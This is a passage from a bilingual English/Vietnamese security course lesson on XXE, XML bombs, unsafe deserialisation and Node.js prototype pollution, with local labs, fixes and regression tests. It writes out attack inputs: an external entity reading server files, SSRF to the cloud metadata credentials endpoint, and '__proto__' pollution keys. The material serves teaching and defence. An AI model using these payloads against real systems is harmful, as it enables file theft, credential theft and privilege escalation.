  <em>Concise answer:</em> Through <strong>gadgets</strong> in application code, frameworks, or Node.js core APIs that read optional configuration keys without checking <code>Object.hasOwn()</code>. For example, when a server spawns a child process with <code>child_process.spawn(cmd, args, opts)</code> and omits <code>opts.shell</code> or <code>opts.env</code>, Node.js falls back to the polluted <code>Object.prototype</code> and picks up attacker-controlled <code>options.shell</code> or <code>options.env</code> (where <code>NODE_OPTIONS</code> takes effect inside the child process's <code>env</code> — the <code>env</code>/<code>shell</code> pollution chain famously exploited in Elastic Kibana <code>CVE-2019-7609</code>), or a template engine picks up a polluted compiler option and executes arbitrary JS.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li><strong>Run all four local scripts</strong> and inspect their outputs: <code>node chay/sec-6-3-xml-deser/01-xxe-va-xml-bomb-demo.mjs</code> and <code>02-yaml-va-deser-nguy-hiem.mjs</code> (mechanism simulations of XXE/XML Bomb and unsafe YAML/deserialisation + real HMAC-SHA256), <code>03-prototype-pollution-va-va-loi.mjs</code> (real V8 Prototype Pollution + real <code>--disable-proto=throw</code>), and <code>node --test chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code> (8 baseline passing tests).</li>
  <li><strong>Fix a real dot-path Prototype Pollution bug:</strong> open <code>chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs</code> and locate <code>// TODO (Bai tap Thuc hanh)</code> above <code>setByPathSafe(target, dotPath, value)</code>. Right now, calling <code>setByPathSafe({}, "__proto__.polluted", true)</code> or <code>setByPathSafe({}, "constructor.prototype.polluted", true)</code> still pollutes <code>Object.prototype</code>! <em>3-step implementation guide:</em> (1) split <code>dotPath</code> by <code>'.'</code>, reject empty segments, and check <strong>every</strong> segment (including the last one!) against <code>FORBIDDEN_KEYS</code>, throwing <code>ERR_PROTOTYPE_POLLUTION_BLOCKED</code>; (2) walk intermediate segments with <code>Object.hasOwn(cur, part)</code> and initialize missing intermediate objects with <code>Object.create(null)</code> instead of <code>{}</code>; (3) assign <code>cur[parts[parts.length - 1]] = value</code> only after all segments pass validation.</li>
  <li><strong>Add Test #9 to the regression suite:</strong> open <code>chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code>, import <code>setByPathSafe</code> from <code>./03-prototype-pollution-va-va-loi.mjs</code>, and add Test #9 with three assertions: (a) <code>setByPathSafe(Object.create(null), "ui.theme", "dark")</code> writes <code>"dark"</code> cleanly with a null-prototype intermediate object; (b) <code>"__proto__.isAdmin"</code> and <code>"constructor.prototype.role"</code> both throw <code>/ERR_PROTOTYPE_POLLUTION_BLOCKED/</code>; (c) <code>({}).isAdmin === undefined</code> and <code>({}).role === undefined</code>. <em>(A verified reference solution for both <code>setByPathSafe</code> and Test #9 is provided in the lesson notes <code>out/sec-6-3-xml-deser.ghichu.md</code> if you get stuck.)</em></li>
  <li><strong>Run the interactive HTTP lab with <code>curl</code>:</strong> start <code>node chay/sec-6-3-xml-deser/05-lab-http-cuc-bo.mjs</code> (on <code>127.0.0.1:18563</code>) and run steps 1–4 of the <code>curl</code> sequence in Section 5B to watch <code>/api/admin-check</code> flip from <code>403</code> to <code>200</code> on <code>/vuln/profile-prefs</code>, stay <code>403</code> on <code>/safe/profile-prefs</code>, reset cleanly via <code>/reset-prototype</code>, and return <code>400</code> on <code>/safe/import-xml</code>. Stop the lab server with <code>Ctrl+C</code> when done.</li>
</ol>
<p><strong>Done when:</strong> running <code>node --test chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code> prints <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code> (after you add Test #9), and you have observed both <code>400 BLOCKED</code> on <code>/safe/import-xml</code> and <code>403 DENIED</code> staying intact on <code>/safe/profile-prefs</code> in the local HTTP lab.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">XXE (XML External Entity)</span><span class="v">Vulnerability (CWE-611) where an XML parser resolves attacker-supplied external entity URIs (<code>file://</code>, <code>http://</code>), leaking local files or triggering SSRF.</span></div>
  <div class="kv"><span class="k">DTD (Document Type Definition)</span><span class="v">An XML header section (<code>&lt;!DOCTYPE ...&gt;</code>) that defines structure and entity macros; disabling DTD completely stops both XXE and XML Bombs.</span></div>
  <div class="kv"><span class="k">Billion Laughs / XML Bomb</span><span class="v">Denial-of-service attack (CWE-776) using nested internal XML entities so a tiny payload expands exponentially in RAM.</span></div>
  <div class="kv"><span class="k">Insecure Deserialisation</span><span class="v">Vulnerability (CWE-502) where reconstructing live objects from untrusted bytes or typed text allows attackers to instantiate dangerous classes or run arbitrary code.</span></div>
  <div class="kv"><span class="k">Gadget / Gadget Chain</span><span class="v">Existing classes or code paths already present in your app or dependencies that an attacker triggers via deserialisation or Prototype Pollution to achieve RCE.</span></div>
  <div class="kv"><span class="k">Prototype Pollution</span><span class="v">JavaScript vulnerability (CWE-1321) where untrusted input mutates shared <code>Object.prototype</code> via keys like <code>__proto__</code> or <code>constructor.prototype</code>, affecting objects process-wide.</span></div>
  <div class="kv"><span class="k">Object.create(null)</span><span class="v">Creates a plain dictionary object with a <code>null</code> prototype so it inherits nothing from <code>Object.prototype</code> and cannot be traversed upward via <code>__proto__</code>.</span></div>
  <div class="kv"><span class="k">SafeConstructor / JSON_SCHEMA</span><span class="v">Restricted YAML parser modes (in Java SnakeYAML and Node.js <code>js-yaml</code>) that allow only passive data types and reject executable or class-constructing tags.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li><strong>Data must stay data:</strong> XXE (<code>CWE-611</code>), unsafe YAML/deserialisation (<code>CWE-502</code>), and Prototype Pollution (<code>CWE-1321</code>) all share one root failure — letting untrusted input alter parser behavior, instantiate live objects, or mutate shared runtime blueprints.</li>
  <li><strong>Kill XXE and XML Bombs at the parser config:</strong> disable DTD and external entities on full XML parsers (<code>disallow-doctype-decl=true</code> in Java, <code>noent: false</code>/<code>dtdload: false</code> in <code>libxmljs</code>, <code>defusedxml</code> in Python); on <code>fast-xml-parser</code> (which does not fetch external entities), set <code>processEntities: false</code> to stop entity bombs and keep the library updated; enforce IMDSv2 as cloud defense in depth; and remember that <code>.svg</code>, <code>.docx</code>, and <code>.xlsx</code> files carry XML under the hood.</li>
  <li><strong>Never deserialise untrusted executable formats:</strong> prefer pure <code>JSON.parse()</code> with strict schemas over Java <code>ObjectInputStream</code>, Jackson <code>enableDefaultTyping()</code>, <code>pickle</code>, PHP <code>unserialize()</code>, or unsafe YAML loaders; verify HMAC-SHA256 signatures whenever state round-trips through clients.</li>
  <li><strong><code>JSON.parse()</code> is safe from RCE tags, NOT from Prototype Pollution:</strong> it preserves <code>"__proto__"</code> and <code>"constructor"</code> as own keys; passing parsed JSON into an unguarded recursive merge or path setter poisons <code>Object.prototype</code> across your entire Node.js server.</li>
  <li><strong>Defend Prototype Pollution in layers:</strong> validate <code>req.body</code> with strict Zod/Ajv schemas instead of deep-merging untrusted objects; block all three keys (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>); check <code>Object.hasOwn()</code>; use <code>Map</code> or <code>Object.create(null)</code> for dynamic dictionaries; and test <code>--disable-proto=throw</code>.</li>
  <li><strong>Lock every parser boundary with regression tests:</strong> keep automated <code>node:test</code> checks in CI so a future library swap or utility refactor can never quietly reopen XXE, unsafe YAML, or Prototype Pollution.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP XML External Entity (XXE) Prevention Cheat Sheet</span><span class="lc-sub">Exact copy-paste parser settings to disable DTD and external entities across Java (DOM, SAX, StAX, JAXB), Node.js, Python, and .NET.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Deserialization Cheat Sheet</span><span class="lc-sub">Language-by-language guidance on replacing unsafe deserialisers, configuring Java ObjectInputFilter, and securing YAML/JSON parsers.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/xxe" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — XXE Injection</span><span class="lc-sub">Free interactive browser labs covering file-read XXE, XXE-to-SSRF, Blind OOB XXE, and XXE inside SVG/DOCX file uploads.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/prototype-pollution" target="_blank" rel="noopener">
  <span class="lc-ico">☣️</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Prototype Pollution</span><span class="lc-sub">Deep visual walkthrough and free labs for both client-side DOM XSS gadgets and server-side Node.js Prototype Pollution escalation.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/611.html" target="_blank" rel="noopener">
  <span class="lc-ico">📋</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-611 — Improper Restriction of XML External Entity Reference</span><span class="lc-sub">Official weakness specification, observed CVE examples, and mitigation taxonomy for XXE vulnerabilities.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/1321.html" target="_blank" rel="noopener">
  <span class="lc-ico">📋</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-1321 — Prototype Pollution</span><span class="lc-sub">Official CWE entry explaining improper modification of object prototype attributes, real JavaScript attack patterns, and defenses.</span></span>
</a>
<a class="link-card" href="/courses/nodejs">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Course: Node.js</span><span class="lc-sub">Review JavaScript's object model, streams, Express middleware, and Node.js runtime flags behind this lesson's demos.</span></span>
</a>
<a class="link-card" href="/courses/spring-boot">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Course: Spring Boot</span><span class="lc-sub">Go deeper into Jackson ObjectMapper DTO binding, SnakeYAML configuration, and Java enterprise backend architecture.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.3 · SSRF, tải file lên và phân tích nguy hiểm</span>
<h2>Khi dữ liệu giả dạng thành lệnh thực thi — XXE, YAML/deserialize nguy hiểm và Prototype Pollution</h2>
<p class="lead">Mọi lập trình viên backend đều gọi bộ phân tích cú pháp (parser) hàng chục lần mỗi tuần — đọc JSON từ body của API, nhập hoá đơn XML hay file bảng tính, nạp tệp cấu hình YAML, hoặc gộp (merge) cài đặt người dùng vào một object. Việc đó nghe có vẻ vô hại vì bạn nghĩ mình chỉ đang đọc <em>dữ liệu tĩnh</em>. Thế nhưng khi bộ phân tích cấu hình lỏng lẻo hoặc được thiết kế để dựng lại đối tượng đang chạy (live executable object), một tài liệu trông hoàn toàn bình thường của kẻ tấn công có thể biến thành lệnh đọc tệp bí mật trên ổ cứng, gọi sang mạng nội bộ (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF</a>), bom làm tràn RAM, leo thang quyền quản trị toàn máy chủ, hoặc thậm chí chạy mã từ xa (RCE — Remote Code Execution). Bài này gom trọn ba họ lỗ hổng phân tích nguy hiểm lớn nhất: <strong>XXE (XML External Entity — thực thể ngoài XML)</strong> (<strong>CWE-611</strong>; trong <strong>OWASP Top 10:2025</strong> thuộc <strong>A02:2025 Security Misconfiguration</strong>, trước là <strong>A05:2021</strong> và đứng riêng ở <strong>A4:2017</strong>) cùng <strong>XML Bomb (bom XML, CWE-776)</strong>; <strong>YAML nguy hiểm và giải tuần tự hoá không an toàn (Insecure Deserialisation)</strong> (<strong>CWE-502</strong>; <strong>A08:2025 Software or Data Integrity Failures</strong>, giữ nguyên mã <strong>A08:2021</strong>, trước là <strong>A8:2017</strong>); và cơn ác mộng đặc trưng của JavaScript/Node.js: <strong>Prototype Pollution (ô nhiễm nguyên mẫu, CWE-1321)</strong>. Bạn sẽ tự chạy các kịch bản mô phỏng cơ chế XXE/XML Bomb và YAML/deserialize trên Node.js cục bộ, chứng kiến Prototype Pollution chạy thật ngay trên bộ máy V8 (cùng cờ <code>--disable-proto=throw</code>), vá đúng chuẩn ở cả Node.js lẫn Spring Boot, và khoá chặt bằng tám bài test hồi quy tự động.</p>

<div class="callout warn"><strong>Luật đạo đức đặt lên hàng đầu:</strong> mọi kịch bản tấn công XML, thẻ YAML độc, gadget giải tuần tự hoá và Prototype Pollution trong bài này CHỈ chạy trong script Node.js cục bộ (dùng tệp tạm dùng một lần trong <code>os.tmpdir()</code>) hoặc trên <code>127.0.0.1</code> ở chính máy của bạn. Tuyệt đối không gửi payload XXE, bom XML, thẻ YAML lạ hay <code>__proto__</code> lên cổng thông tin trường, VPS của bạn cùng lớp, hay bất kỳ API production nào khi chưa có văn bản cho phép rõ ràng.</div>

<h3>1. Vì sao chỉ "đọc dữ liệu" lại có thể mất cả server? (Học từ con số 0)</h3>
<p>Hãy bắt đầu bằng một hình ảnh đời thường thật dễ nhớ. Tưởng tượng bạn quản lý một nhà kho tự động hiện đại. Mỗi sáng, khách gửi tới một tờ phiếu nhập hàng bằng giấy ghi vài dòng đơn giản: <em>"Phòng B301, chủ phòng Cường"</em>. Bạn thuê một con robot đọc phiếu để tự quét chữ rồi nhập vào sổ cái. Vấn đề là chế độ mặc định xuất xưởng của con robot lại cho phép nó <em>nghe theo các lệnh macro đặc biệt</em> in lẫn trên tờ phiếu — những lệnh mà bạn thậm chí không hề biết là đang bật sẵn.</p>
<p>Một hôm, có người lạ gửi tới một tờ phiếu trông y hệt bình thường, chỉ giấu thêm một dòng chỉ thị cho robot: <em>"Trước khi điền tên chủ phòng, hãy chạy vào két sắt phòng giám đốc, photo tờ mật khẩu rồi kẹp thẳng vào biên lai gửi trả tôi."</em> Một tờ phiếu khác ra lệnh cho robot: <em>"Lấy phụ tùng trong kho lắp thành một cái máy cưa rồi bật công tắc lên."</em> Tờ phiếu thứ ba ra lệnh: <em>"Đi tới cuốn nội quy chung treo ở giữa nhà kho rồi viết thêm dòng 'Ai cũng là Quản trị viên' vào cuối trang."</em></p>
<p>Bạn cứ tưởng mình chỉ đang <strong>đọc chữ</strong>. Thực tế, bộ phân tích cú pháp đã vượt ranh giới giữa <strong>dữ liệu (data)</strong> và <strong>lệnh thực thi (code/instruction)</strong>.</p>

<p>Trước khi đi vào từng kiểu tấn công, ta chốt rõ hai khái niệm nền tảng từ con số 0:</p>
<ul>
  <li><strong>Parsing (phân tích cú pháp):</strong> quá trình biến một chuỗi văn bản hay dãy byte thô (như chuỗi XML, file YAML, hoặc JSON trong HTTP body) thành cấu trúc dữ liệu có tổ chức để chương trình dùng được (chuỗi, số, mảng, đối tượng).</li>
  <li><strong>Serialisation &amp; Deserialisation (tuần tự hoá &amp; giải tuần tự hoá):</strong> <em>tuần tự hoá</em> là "đóng băng" một đối tượng đang sống trong RAM (gồm dữ liệu các trường, và ở một số định dạng còn kèm cả tên lớp class cùng hàm) thành chuỗi văn bản hoặc luồng byte để gửi qua mạng, cất vào Redis, hay đặt vào cookie. <em>Giải tuần tự hoá (deserialize)</em> là bước ngược lại: "rã đông" chuỗi hoặc luồng byte đó trở lại thành một đối tượng sống trong RAM.</li>
</ul>

<p><strong>Sinh viên làm đồ án SWP391, đi thực tập OJT hay vận hành web thật gặp những lỗi này ở đâu?</strong> Nhiều hơn bạn tưởng rất nhiều:</p>
<ul>
  <li><strong>"App em chỉ dùng JSON!" — nhưng lại có tính năng tải file lên:</strong> nhập bảng điểm <code>.xlsx</code>, xuất báo cáo từ mẫu <code>.docx</code>, hay cho người dùng tải lên ảnh logo <code>.svg</code> (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>). Bên dưới vỏ bọc, <code>.svg</code> chính là XML thuần, còn <code>.docx</code>/<code>.xlsx</code>/<code>.pptx</code> là tệp nén ZIP chứa đầy tệp XML bên trong!</li>
  <li><strong>Tích hợp doanh nghiệp khi đi OJT:</strong> cổng ngân hàng, hoá đơn điện tử chuẩn XML ở Việt Nam, xác thực tập trung SAML SSO (Single Sign-On — đăng nhập một lần), và các dịch vụ SOAP cũ bên Java/Spring Boot đều giao tiếp bằng XML.</li>
  <li><strong>Nhập tệp cấu hình hoặc quy trình của người dùng:</strong> các công cụ cho dev, mẫu CI/CD, hoặc trình tạo biểu mẫu cho phép người dùng dán/tải tệp YAML lên server để phân tích.</li>
  <li><strong>Gộp cài đặt JSON lồng nhau trong Node.js:</strong> một hàm tiện ích kiểu <code>deepMerge(defaultConfig, req.body)</code> hoặc bộ đọc chuỗi truy vấn URL biến <code>?__proto__[isAdmin]=true</code> thành thao tác ghi object lồng nhau — chính là cây cầu nối từ Gán hàng loạt (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Bài 3.3</a>) và NoSQL injection (<a href="/courses/web-security/learn?lessonSlug=sec-1-2-nosql">Bài 1.2</a>) sang Prototype Pollution toàn máy chủ.</li>
</ul>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật đang chạy production:</strong> ngày 14/11/2026, khi dựng lại lỗi tải tệp trên phòng lab MinIO cục bộ (chưa ghi nhận khai thác trên production), một dự án sinh viên thật phát hiện hai luồng cấp URL ký sẵn (presigned URL) lên R2 ký nguyên vẹn <code>Content-Type</code> do client tự khai — cho phép các định dạng nội dung chủ động như HTML, SVG, JS và XML nằm trên bucket media với đúng kiểu MIME hoạt động. Bản sửa đã đưa mọi đường tải lên đi qua hàm chốt chung <code>safePresignContentType()</code> để hạ HTML, SVG, JS và XML (kiểm theo kiểu MIME <em>hoặc</em> đuôi tệp) xuống <code>application/octet-stream</code>. Sự việc đó nhấn mạnh đúng nguyên tắc cốt lõi của bài này: <strong>XML và SVG là định dạng chủ động, có thể bị bộ phân tích thực thi — tuyệt đối không xem chúng như văn bản hay điểm ảnh vô hại.</strong></div>

<p>Hãy giữ bản đồ 4 họ lỗ hổng này trong đầu khi ta bóc tách lần lượt từng phần:</p>
<table>
  <thead>
    <tr>
      <th>Họ lỗ hổng</th>
      <th>Định dạng đầu vào</th>
      <th>Nguyên nhân gốc</th>
      <th>CWE &amp; OWASP Top 10:2025</th>
      <th>Hậu quả điển hình</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>XXE &amp; XML Bomb</strong></td>
      <td>XML, SVG, DOCX, XLSX, SAML, SOAP</td>
      <td>Bộ phân tích để mở DTD và Thực thể ngoài (External Entities)</td>
      <td><code>CWE-611</code>, <code>CWE-776</code> · <code>A02:2025</code> (trước là <code>A05:2021</code>, <code>A4:2017</code>)</td>
      <td>Đọc tệp bí mật trên đĩa, kích hoạt SSRF tới Cloud Metadata, làm tràn RAM gây sập dịch vụ (DoS)</td>
    </tr>
    <tr>
      <td><strong>Phân tích YAML nguy hiểm</strong></td>
      <td>YAML (<code>.yml</code> / <code>.yaml</code>)</td>
      <td>Bộ phân tích cho chạy thẻ tạo hàm hoặc tạo đối tượng lớp bất kỳ (<code>!!js/function</code>, <code>!!javax...</code>)</td>
      <td><code>CWE-502</code> · <code>A08:2025</code> (giữ <code>A08:2021</code>, trước là <code>A8:2017</code>)</td>
      <td>Chạy mã JavaScript / Java / Python tuỳ ý (RCE), bom bí danh YAML làm treo CPU/RAM</td>
    </tr>
    <tr>
      <td><strong>Giải tuần tự hoá không an toàn</strong></td>
      <td>Luồng nhị phân Java, PHP <code>serialize</code>, Python <code>pickle</code>, Jackson default typing</td>
      <td>Dựng lại lớp tuỳ ý từ byte lạ vô tình kích hoạt các hàm "linh kiện" (gadget) sẵn có</td>
      <td><code>CWE-502</code> · <code>A08:2025</code> (giữ <code>A08:2021</code>, trước là <code>A8:2017</code>)</td>
      <td>Chạy mã từ xa (RCE), vượt xác thực, giả mạo trạng thái phiên</td>
    </tr>
    <tr>
      <td><strong>Prototype Pollution (Ô nhiễm nguyên mẫu)</strong></td>
      <td>JSON body hoặc query string đưa vào hàm merge sâu / gán đường dẫn JS</td>
      <td>Ghi các khoá do kẻ xấu kiểm soát như <code>__proto__</code> hoặc <code>constructor.prototype</code> làm sửa bản mẫu chung <code>Object.prototype</code></td>
      <td><code>CWE-1321</code> · (rủi ro đặc trưng hệ sinh thái JS/Node.js; kéo theo <code>A01:2025</code> / <code>A05:2025</code>)</td>
      <td>Vượt phân quyền toàn tiến trình (<code>isAdmin</code>), DOM XSS ở trình duyệt, RCE qua gadget của Node.js</td>
    </tr>
  </tbody>
</table>

<h3>2. XXE (XML External Entity) &amp; XML Bomb — khi tệp XML tự đi đọc ổ cứng và gọi SSRF</h3>
<p>Để hiểu <strong>XXE (XML External Entity — Thực thể ngoài XML)</strong> từ con số 0, bạn chỉ cần biết một tính năng ra đời từ thập niên 1990 trong chuẩn XML: <strong>DTD (Document Type Definition — Định nghĩa kiểu tài liệu)</strong> và <strong>Entity (Thực thể)</strong>.</p>
<p>Hãy hình dung một XML entity giống như phím tắt gõ nhanh (macro tìm-và-thay-thế). Thực ra bạn đã dùng năm thực thể dựng sẵn của XML mỗi khi viết HTML: <code>&amp;lt;</code> sẽ được thay thành <code>&lt;</code>, còn <code>&amp;amp;</code> được thay thành <code>&amp;</code>. Chuẩn XML 1.0 còn cho phép một tài liệu chèn thêm phần đầu <code>&lt;!DOCTYPE ...&gt;</code> để tự định nghĩa <em>thực thể riêng</em>:</p>
<ul>
  <li><strong>Thực thể nội bộ (Internal entity):</strong> <code>&lt;!ENTITY school "FPT University"&gt;</code>. Hễ bộ phân tích gặp chữ <code>&amp;school;</code> ở bên dưới, nó tự thay bằng <code>FPT University</code>.</li>
  <li><strong>Thực thể ngoài (External entity):</strong> <code>&lt;!ENTITY secret SYSTEM "file:///etc/hostname"&gt;</code>. Hãy chú ý từ khoá <code>SYSTEM</code> đi kèm một đường dẫn URI! Bạn vừa ra lệnh cho bộ phân tích XML: <em>"Hãy tự mở tệp đó trên ổ cứng máy chủ — hoặc tự gọi URL HTTP đó qua mạng — rồi dán toàn bộ nội dung đọc được vào chỗ có chữ <code>&amp;secret;</code>!"</em></li>
</ul>
<p>Chính tính năng đó sinh ra lỗ hổng <strong>XXE (CWE-611)</strong>. Khi máy chủ của bạn đọc XML lạ mà quên tắt DTD và thực thể ngoài, bản thân bộ phân tích XML lập tức biến thành vừa là <strong>công cụ đọc tệp nội bộ</strong>, vừa là <strong>trình gọi SSRF hộ kẻ xấu</strong> (nối thẳng với những gì bạn vừa học ở <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>)!</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Kẻ xấu tạo XML cài DTD</span><span class="lz-d">Kẻ tấn công gửi tệp XML lịch đặt phòng (hoặc tệp <code>.svg</code> / <code>.xlsx</code>) chứa khai báo <code>&lt;!DOCTYPE ... [&lt;!ENTITY steal SYSTEM "file:///..."&gt;]&gt;</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Parser có lỗ tự giải URI</span><span class="lz-d">Vì DTD và thực thể ngoài đang bật, bộ phân tích tự mở tệp trên ổ cứng (hoặc tự gọi <code>http://169.254.169.254/...</code> từ bên trong mạng VPC đám mây).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Parser thay thế &amp;steal;</span><span class="lz-d">Nội dung tệp bí mật hoặc JSON Cloud Metadata được chèn thẳng vào vị trí <code>&amp;steal;</code> trong thẻ <code>&lt;owner&gt;</code> ngay trước khi logic nghiệp vụ của bạn kịp chạy.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Bí mật chảy ra ngoài</span><span class="lz-d">Ứng dụng lưu hoặc trả lại trường <code>owner</code> vừa phân tích trong phản hồi HTTP (hoặc trong thông báo lỗi), trao thẳng bí mật của server cho kẻ xấu.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-3-xml-deser-a1.webp" alt="Cơ chế XXE biến bộ phân tích XML thành công cụ đọc tệp nội bộ và gọi SSRF: chỉ thị thực thể ngoài giấu trong tài liệu XML đánh lừa trình phân tích đọc tệp bí mật trên ổ cứng máy chủ và gọi vào kho metadata nội bộ, rồi trả cả hai ra trong kết quả phân tích."></p>
<p><em>Hình trên:</em> cách XXE chiếm quyền bộ phân tích XML từ bên trong. Để ý rằng code ứng dụng của bạn không hề gọi <code>fs.readFile()</code> hay <code>fetch()</code> — chính bộ phân tích XML đã tự làm cả hai việc đó khi ngoan ngoãn nghe theo thẻ <code>&lt;!ENTITY ... SYSTEM ...&gt;</code> giấu trong tệp.</p>

<p><strong>Nếu thực thể ngoài đã bị chặn, hoặc trên đĩa chẳng có tệp bí mật nào — thì DTD có còn nguy hiểm không?</strong> CÓ! Ngay cả khi chỉ dùng <em>thực thể nội bộ</em> (không hề đụng <code>file://</code> hay <code>http://</code>), kẻ tấn công vẫn có thể tung ra đòn <strong>Billion Laughs</strong> (còn gọi là <strong>XML Bomb — bom XML, CWE-776</strong>). Thực thể <code>e1</code> lặp lại <code>e0</code> tám lần; <code>e2</code> lặp <code>e1</code> tám lần; <code>e3</code> lặp <code>e2</code> tám lần… Trong bản demo ngay bên dưới, chỉ <strong>năm tầng lồng</strong> (<code>e0</code>→<code>e5</code>, mỗi tầng ×8) đã nhân <code>e0</code> lên 8^5 = <strong>32.768 lần</strong>; còn bản gốc (<strong>9–10 tầng lồng</strong>, mỗi tầng ×10 — vẫn chưa tới 1 KB chữ XML) mới nở ra hàng tỷ ký tự trong RAM và đánh sập tiến trình backend vì tràn bộ nhớ (Out-Of-Memory)! (Ta sẽ đào sâu thêm về nhóm tấn công từ chối dịch vụ do payload ở <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>.)</p>

<p><strong>Quan sát cả ba cơ chế tấn công XML — và ranh giới phòng thủ — trong kịch bản mô phỏng cục bộ.</strong> Lưu ý rõ: tệp <code>chay/sec-6-3-xml-deser/01-xxe-va-xml-bomb-demo.mjs</code> dùng parser tự viết tối giản để <strong>mô phỏng cơ chế, không phải thư viện XML thật</strong> (nó tạo một tệp <code>.env</code> giả dùng một lần trong <code>os.tmpdir()</code>, in dòng <code>[SIMULATED-SSRF-FETCH]</code> để mô phỏng bước gọi HTTP mà không mở kết nối mạng thật, và đặt mức trần cho XML Bomb để không làm treo máy bạn). Trong bài này chỉ Demo 3 (V8 và <code>--disable-proto=throw</code>) là khai thác chạy thật trên runtime. Tương tự, hàm <code>parseXmlSafe()</code> bên dưới chỉ là <strong>parser đồ chơi không phụ thuộc gói ngoài dùng để dạy học</strong> — câu lệnh regex bên trong chỉ minh hoạ việc từ chối <code>DOCTYPE</code>/<code>ENTITY</code> trong bản demo này; ngoài production, <strong>tuyệt đối không</strong> dùng regex để parse XML hay chặn XXE mà phải cấu hình trực tiếp ở parser XML thật (như <code>DocumentBuilderFactory.setFeature(...)</code> ở Mục 5C).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy trên máy bạn: node chay/sec-6-3-xml-deser/01-xxe-va-xml-bomb-demo.mjs</span>
<span class="tok-comment">// Parser đồ chơi CHỈ ĐỂ DẠY HỌC (không cài gói) — ở production phải cấu hình parser XML thật (xem Mục 5C), KHÔNG dùng regex!</span>
const STANDARD_ENTITIES = Object.freeze({
  amp: '&amp;', lt: '&lt;', gt: '&gt;', quot: '"', apos: "'",
});

export function parseXmlSafe(xml) {
  if (typeof xml !== 'string') {
    throw new Error('ERR_XML_INVALID_TYPE: XML payload must be a string');
  }
  if (Buffer.byteLength(xml, 'utf8') &gt; MAX_XML_BYTES) {
    throw new Error(&#96;ERR_XML_TOO_LARGE: exceeds &#36;{MAX_XML_BYTES} bytes&#96;);
  }
  <span class="tok-comment">// Minh hoạ ở parser đồ chơi việc từ chối DOCTYPE/ENTITY (production dùng cấu hình parser thật như setFeature, KHÔNG dùng regex)</span>
  if (/&lt;!&#92;s*(DOCTYPE|ENTITY)&#92;b/i.test(xml)) {
    throw new Error('ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled');
  }
  const roomRaw = xml.match(/&lt;room&gt;([^&lt;]*)&lt;&#92;/room&gt;/)?.[1];
  const ownerRaw = xml.match(/&lt;owner&gt;([^&lt;]*)&lt;&#92;/owner&gt;/)?.[1];
  if (roomRaw === undefined || ownerRaw === undefined) {
    throw new Error('ERR_XML_SCHEMA: missing required &lt;room&gt; or &lt;owner&gt; element');
  }
  return {
    room: decodeStandardEntitiesOnly(roomRaw.trim()),
    owner: decodeStandardEntitiesOnly(ownerRaw.trim()),
  };
}</code></pre>

<div class="out">=== PHASE A: VULNERABLE XML PARSER (DTD + External Entities ENABLED) ===

[UNSAFE] 1) Normal XML booking
  room=B301
  owner=Cuong &amp;amp; Team

[UNSAFE] 2) XXE Attack — Local File Read (file://)
  room=B301
  owner=DB_URL=postgres://labflow:FAKE_DEMO_PASSWORD_2026@127.0.0.1:5432/labflow | JWT_SECRET=FAKE_JWT_DEMO_KEY

[UNSAFE] 3) XXE Attack — SSRF to Cloud Metadata (169.254.169.254)
  [SIMULATED-SSRF-FETCH] XML parser requested http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-role
  room=B301
  owner={"Role":"labflow-ec2-role","AccessKeyId":"ASIA_FAKE_DEMO_KEY","Token":"FAKE_IMDS_TOKEN"}

[UNSAFE] 4) XML Bomb — Billion Laughs (nested entity expansion)
  BOMB DETECTED! input=381 bytes -&gt; expanded&gt;204800 bytes (capped at 524362 bytes, expansions=37449)

=== PHASE B: HARDENED XML PARSER (DTD &amp; ENTITY DISABLED) ===

[SAFE] 1) Normal XML booking
  PASS -&gt; room=B301 | owner=Cuong &amp; Team

